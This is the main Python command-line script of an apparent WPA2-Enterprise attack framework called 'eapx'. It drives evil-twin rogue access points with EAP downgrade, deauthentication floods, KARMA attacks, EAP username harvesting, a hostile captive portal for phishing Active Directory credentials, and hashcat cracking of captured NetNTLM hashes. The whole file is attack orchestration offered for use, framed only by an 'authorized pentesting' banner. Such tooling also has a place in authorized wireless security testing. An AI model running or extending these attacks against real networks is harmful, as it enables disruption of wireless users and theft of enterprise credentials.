#!/usr/bin/env python3
import argparse
import sys
import os
import shutil
import threading

# Add current directory to path so modules can be imported
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

BANNER = """
███████╗ █████╗ ██████╗ ██╗  ██╗
██╔════╝██╔══██╗██╔══██╗╚██╗██╔╝
█████╗  ███████║██████╔╝ ╚███╔╝
██╔══╝  ██╔══██║██╔═══╝  ██╔██╗
███████╗██║  ██║██║     ██╔╝ ██╗
╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝  ╚═╝
  WPA2-Enterprise Attack Framework
  github.com/babySAMRAT/eapx
  For authorized pentesting only
"""

REQUIRED_TOOLS = [
    "hostapd", "airmon-ng", "aireplay-ng",
    "airodump-ng", "openssl", "macchanger", "iwconfig"
]


def check_deps():
    missing = [tool for tool in REQUIRED_TOOLS if shutil.which(tool) is None]
    if missing:
        print(f"[!] Missing tools: {', '.join(missing)}")
        print(f"[!] Run: sudo apt install -y {' '.join(missing)}")
        sys.exit(1)
    print("[+] All dependencies found")


# ── COMMANDS ──────────────────────────────────────────────────

def cmd_setup(args):
    check_deps()
    from modules.cert_wizard import generate_certs
    generate_certs()
    print("\n[+] Setup complete. You can now run attacks.")


def cmd_scan(args):
    check_deps()
    from modules.scanner import scan_enterprise_networks
    from modules.rogue_ap import enable_monitor_mode, disable_monitor_mode
    
    iface = enable_monitor_mode(args.iface)
    try:
        nets = scan_enterprise_networks(iface, args.time)
        if not nets:
            print("[!] No WPA2-Enterprise networks found.")
        else:
            print(f"\n[+] Found {len(nets)} enterprise network(s)")
            print("╔══════════════════════╦═══════════════════╦══════════╗")
            print("║ BSSID                ║ ESSID             ║ Channel  ║")
            print("╠══════════════════════╬═══════════════════╬══════════╣")
            for net in nets:
                print(f"║ {net['bssid']:<20} ║ {net['essid']:<17} ║ ch {net['channel']:<5} ║")
            print("╚══════════════════════╩═══════════════════╩══════════╝")
    finally:
        disable_monitor_mode(iface)


def cmd_attack(args):
    check_deps()
    from modules.rogue_ap import enable_monitor_mode, disable_monitor_mode, launch_ap
    
    iface = enable_monitor_mode(args.iface)
    try:
        essid = args.essid
        bssid = getattr(args, "bssid", None)
        channel = args.channel

        if not essid:
            from modules.scanner import interactive_target_select
            target = interactive_target_select(iface, args.scan_time)
            if not target:
                sys.exit(1)
            essid = target["essid"]
            bssid = target["bssid"]
            channel = int(target["channel"])

        attacks_run = []

        if args.probe and bssid:
            from modules.eap_probe import probe_eap_methods
            probe_eap_methods(iface, bssid, essid)
            attacks_run.append("EAP Method Probe")

        if args.harvest:
            from modules.identity import harvest_identities
            # Run harvest passively for 30 seconds
            harvest_identities(iface, duration=30)
            attacks_run.append("EAP Identity Harvesting (30s)")

        if args.autocrack:
            from modules.autocrack import watch_and_crack
            t_crack = threading.Thread(target=watch_and_crack, daemon=True)
            t_crack.start()
            attacks_run.append("Auto-Crack Pipeline")

        if args.deauth and bssid:
            from modules.deauth import deauth_attack
            t_deauth = threading.Thread(
                target=deauth_attack,
                args=(iface, bssid, None, 100, False), # Send 100 deauths
                daemon=True
            )
            t_deauth.start()
            attacks_run.append(f"Deauth Attack → {bssid}")

        attacks_run.append(f"Evil Twin AP → {essid} ch{channel} [{args.negotiate}]")

        launch_ap(
            iface=iface,
            ssid=essid,
            channel=channel,
            negotiate=args.negotiate,
            bssid=bssid if args.clone_mac else None,
            boost_tx=args.boost
        )

        if args.report:
            from report.reporter import generate_report
            generate_report(essid, bssid or "unknown", channel, attacks_run)

    finally:
        disable_monitor_mode(iface)


def cmd_deauth(args):
    check_deps()
    from modules.rogue_ap import enable_monitor_mode, disable_monitor_mode
    from modules.deauth import deauth_attack
    
    iface = enable_monitor_mode(args.iface)
    try:
        deauth_attack(iface, args.bssid, getattr(args, "client", None), args.count, args.continuous)
    finally:
        disable_monitor_mode(iface)


def cmd_harvest(args):
    check_deps()
    from modules.rogue_ap import enable_monitor_mode, disable_monitor_mode
    from modules.identity import harvest_identities
    
    iface = enable_monitor_mode(args.iface)
    try:
        harvest_identities(iface, args.time)
    finally:
        disable_monitor_mode(iface)


def cmd_karma(args):
    check_deps()
    from modules.rogue_ap import enable_monitor_mode, disable_monitor_mode
    from modules.karma import start_karma
    
    iface = enable_monitor_mode(args.iface)
    try:
        start_karma(iface)
    finally:
        disable_monitor_mode(iface)


def cmd_portal(args):
    check_deps()
    from modules.rogue_ap import enable_monitor_mode, disable_monitor_mode, launch_ap
    from modules.hostile_portal import start_portal
    
    iface = enable_monitor_mode(args.iface)
    try:
        t = threading.Thread(
            target=launch_ap,
            kwargs=dict(
                iface=iface,
                ssid=args.essid,
                channel=args.channel,
                negotiate="balanced",
                bssid=None,
                boost_tx=True
                # Open AP configs are handled slightly differently in real deployment but
                # we'll stick to the requested structure where launch_ap uses rogue_ap logic.
            ),
            daemon=True
        )
        t.start()
        start_portal()
    finally:
        disable_monitor_mode(iface)


def cmd_crack(args):
    from modules.autocrack import crack_hash
    if not os.path.exists(args.file):
        print(f"[!] File not found: {args.file}")
        return
        
    with open(args.file, "r") as f:
        for line in f:
            line = line.strip()
            if line:
                crack_hash(line, args.mode)


def cmd_report(args):
    from report.reporter import generate_report
    generate_report(
        getattr(args, "essid", "unknown"),
        getattr(args, "bssid", "unknown"),
        getattr(args, "channel", 6),
        ["Manual report generation"]
    )


def cmd_menu(args):
    print(BANNER)
    print("╔══════════════════════════════════════╗")
    print("║         SELECT ATTACK MODE           ║")
    print("╠══════════════════════════════════════╣")
    print("║  1.  Setup (certs + dep check)       ║")
    print("║  2.  Scan enterprise networks        ║")
    print("║  3.  Full auto attack                ║")
    print("║  4.  Evil twin + creds only          ║")
    print("║  5.  Deauth attack                   ║")
    print("║  6.  KARMA attack                    ║")
    print("║  7.  Passive identity harvest        ║")
    print("║  8.  Hostile portal                  ║")
    print("║  9.  Crack hashes                    ║")
    print("║  10. Generate report                 ║")
    print("╚══════════════════════════════════════╝")

    choice = input("\n[?] Enter number: ").strip()
    
    class ArgsMock: pass

    if choice == "1":
        a = ArgsMock()
        cmd_setup(a)

    elif choice == "2":
        iface = input("[?] Interface (e.g. wlan0): ").strip()
        t = input("[?] Duration in seconds (default 15): ").strip() or "15"
        a = ArgsMock(); a.iface = iface; a.time = int(t)
        cmd_scan(a)

    elif choice == "3":
        iface = input("[?] Interface (e.g. wlan0): ").strip()
        essid = input("[?] Target ESSID (blank = auto-scan): ").strip() or None
        bssid = input("[?] Target BSSID (blank if auto): ").strip() or None
        ch    = input("[?] Channel (default 6): ").strip() or "6"
        mode  = input("[?] Negotiate [balanced/gtc-downgrade/default]: ").strip() or "balanced"
        
        a = ArgsMock()
        a.iface=iface; a.essid=essid; a.bssid=bssid
        a.channel=int(ch); a.negotiate=mode; a.scan_time=15
        a.deauth=True; a.clone_mac=True; a.boost=True
        a.probe=True; a.harvest=True; a.autocrack=True; a.report=True
        cmd_attack(a)

    elif choice == "4":
        iface = input("[?] Interface (e.g. wlan0): ").strip()
        essid = input("[?] Target ESSID: ").strip()
        bssid = input("[?] Target BSSID (optional): ").strip() or None
        ch    = input("[?] Channel (default 6): ").strip() or "6"
        mode  = input("[?] Negotiate [balanced/gtc-downgrade/default]: ").strip() or "balanced"
        
        a = ArgsMock()
        a.iface=iface; a.essid=essid; a.bssid=bssid
        a.channel=int(ch); a.negotiate=mode; a.scan_time=15
        a.deauth=False; a.clone_mac=False; a.boost=True
        a.probe=False; a.harvest=False; a.autocrack=False; a.report=False
        cmd_attack(a)

    elif choice == "5":
        iface = input("[?] Interface (e.g. wlan0): ").strip()
        bssid  = input("[?] Target AP BSSID: ").strip()
        client = input("[?] Client MAC (blank = broadcast): ").strip() or None
        cnt    = input("[?] Packet count (0 for continuous, default 100): ").strip() or "100"
        
        a = ArgsMock(); a.iface=iface; a.bssid=bssid; a.client=client
        a.count=int(cnt); a.continuous=(cnt == "0")
        cmd_deauth(a)

    elif choice == "6":
        iface = input("[?] Interface (e.g. wlan0): ").strip()
        a = ArgsMock(); a.iface = iface
        cmd_karma(a)

    elif choice == "7":
        iface = input("[?] Interface (e.g. wlan0): ").strip()
        t = input("[?] Duration in seconds (default 60): ").strip() or "60"
        a = ArgsMock(); a.iface=iface; a.time=int(t)
        cmd_harvest(a)

    elif choice == "8":
        iface = input("[?] Interface (e.g. wlan0): ").strip()
        essid = input("[?] ESSID for open AP: ").strip()
        ch    = input("[?] Channel (default 6): ").strip() or "6"
        a = ArgsMock(); a.iface=iface; a.essid=essid; a.channel=int(ch); a.boost=True
        cmd_portal(a)

    elif choice == "9":
        f = input("[?] Hash file path: ").strip()
        m = input("[?] Mode [5500=NTLMv1 / 5600=NTLMv2]: ").strip() or "5500"
        a = ArgsMock(); a.file=f; a.mode=int(m)
        cmd_crack(a)

    elif choice == "10":
        essid = input("[?] ESSID: ").strip() or "unknown"
        bssid = input("[?] BSSID: ").strip() or "unknown"
        ch    = input("[?] Channel: ").strip() or "6"
        a = ArgsMock(); a.essid=essid; a.bssid=bssid; a.channel=int(ch)
        cmd_report(a)

    else:
        print("[!] Invalid option")


# ── ARGUMENT PARSER ─────────────────────────────────────────────

def main():
    if os.geteuid() != 0 and sys.argv[1:2] != ["menu"] and sys.argv[1:2] != ["crack"] and sys.argv[1:2] != ["report"]:
        print("[!] This tool must be run as root (sudo)")
        sys.exit(1)

    parser = argparse.ArgumentParser(
        prog="eapx",
        description="WPA2-Enterprise Attack Framework\n"
                    "github.com/babySAMRAT/eapx",
        formatter_class=argparse.RawTextHelpFormatter
    )
    
    sub = parser.add_subparsers(dest="command", required=True)

    # 1. menu
    sub.add_parser("menu", help="Interactive numbered menu guiding the user through attacks")

    # 2. setup
    sub.add_parser("setup", help="Checks system binaries and generates fake RADIUS certs")

    # 3. scan
    p_scan = sub.add_parser("scan", help="Scan for WPA2-Enterprise (MGT auth) networks")
    p_scan.add_argument("-i", "--iface", required=True, help="Interface to use (e.g. wlan0)")
    p_scan.add_argument("-t", "--time", type=int, default=15, help="Scan duration in seconds")

    # 4. attack
    p_attack = sub.add_parser("attack", help="Full automated attack pipeline")
    p_attack.add_argument("-i", "--iface", required=True, help="Interface to use")
    p_attack.add_argument("--essid", default=None, help="Target ESSID (bypasses interactive scan)")
    p_attack.add_argument("--bssid", default=None, help="Target BSSID")
    p_attack.add_argument("--channel", type=int, default=6, help="Target channel")
    p_attack.add_argument("--negotiate", choices=["balanced", "gtc-downgrade", "default"], default="balanced", help="EAP negotiation mode")
    p_attack.add_argument("--no-deauth", dest="deauth", action="store_false", default=True, help="Skip deauthentication attack")
    p_attack.add_argument("--no-clone-mac", dest="clone_mac", action="store_false", default=True, help="Skip MAC cloning")
    p_attack.add_argument("--no-boost", dest="boost", action="store_false", default=True, help="Skip TX power boosting to 30dBm")
    p_attack.add_argument("--no-probe", dest="probe", action="store_false", default=True, help="Skip silent EAP method probing")
    p_attack.add_argument("--no-harvest", dest="harvest", action="store_false", default=True, help="Skip passive username capture")
    p_attack.add_argument("--no-autocrack", dest="autocrack", action="store_false", default=True, help="Skip auto hash cracking pipeline")
    p_attack.add_argument("--no-report", dest="report", action="store_false", default=True, help="Skip markdown report generation")
    p_attack.add_argument("--scan-time", type=int, default=15, help="Duration for interactive scan if --essid is omitted")

    # 5. deauth
    p_deauth = sub.add_parser("deauth", help="802.11 deauthentication attack via scapy")
    p_deauth.add_argument("-i", "--iface", required=True)
    p_deauth.add_argument("--bssid", required=True, help="Target AP MAC address")
    p_deauth.add_argument("--client", default=None, help="Target Client MAC (omit for broadcast)")
    p_deauth.add_argument("--count", type=int, default=100, help="Number of deauth frames to send")
    p_deauth.add_argument("--continuous", action="store_true", help="Loop deauths indefinitely")

    # 6. harvest
    p_harvest = sub.add_parser("harvest", help="Passive EAP identity (username) harvester")
    p_harvest.add_argument("-i", "--iface", required=True)
    p_harvest.add_argument("-t", "--time", type=int, default=60, help="Sniff duration in seconds")

    # 7. karma
    p_karma = sub.add_parser("karma", help="KARMA attack via scapy probe sniffing")
    p_karma.add_argument("-i", "--iface", required=True)

    # 8. portal
    p_portal = sub.add_parser("portal", help="Hostile captive portal for AD cred phishing")
    p_portal.add_argument("-i", "--iface", required=True)
    p_portal.add_argument("--essid", required=True, help="SSID for the rogue open AP")
    p_portal.add_argument("--channel", type=int, default=6)

    # 9. crack
    p_crack = sub.add_parser("crack", help="Offline dictionary attack with hashcat")
    p_crack.add_argument("-f", "--file", required=True, help="File containing grabbed hashes")
    p_crack.add_argument("-m", "--mode", type=int, default=5500, help="5500 (NetNTLMv1) or 5600 (NetNTLMv2)")

    # 10. report
    p_report = sub.add_parser("report", help="Generate markdown pentest report from loot")
    p_report.add_argument("--essid", default="unknown")
    p_report.add_argument("--bssid", default="unknown")
    p_report.add_argument("--channel", type=int, default=6)

    args = parser.parse_args()

    if args.command != "crack" and args.command != "report":
        print(BANNER)

    dispatch = {
        "menu":    cmd_menu,
        "setup":   cmd_setup,
        "scan":    cmd_scan,
        "attack":  cmd_attack,
        "deauth":  cmd_deauth,
        "harvest": cmd_harvest,
        "karma":   cmd_karma,
        "portal":  cmd_portal,
        "crack":   cmd_crack,
        "report":  cmd_report,
    }
    
    dispatch[args.command](args)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user. Exiting.")
        sys.exit(0)
